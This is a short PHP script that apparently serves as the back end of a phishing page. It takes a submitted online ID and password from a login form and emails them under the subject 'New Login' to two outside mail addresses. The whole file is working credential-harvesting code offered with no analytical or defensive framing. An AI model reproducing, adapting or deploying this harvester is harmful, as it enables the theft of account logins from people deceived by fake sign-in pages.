<?php
$ip = getenv("REMOTE_ADDR");	

if(!empty($_POST)) {
 $ai= $_POST['ai'];
 $pr = $_POST['pr'];
 
		$to = "kizzy@mailo.com,logreport202@gmail.com";
		
		
         $subject = "New Login : ip";
		 
		 $message =  "Online ID            : ".$ai."\r\n";
         $message .= "Password           : ".$pr."\r\n";
		 
		$header = "Content type: xeuztech \r\n";
         $header .= "MIME-Version: 1.0\r\n";
         $header .= "Content-type: text/html\r\n";
		 
		 mail ($to,$subject,$message,$header);
}
?>
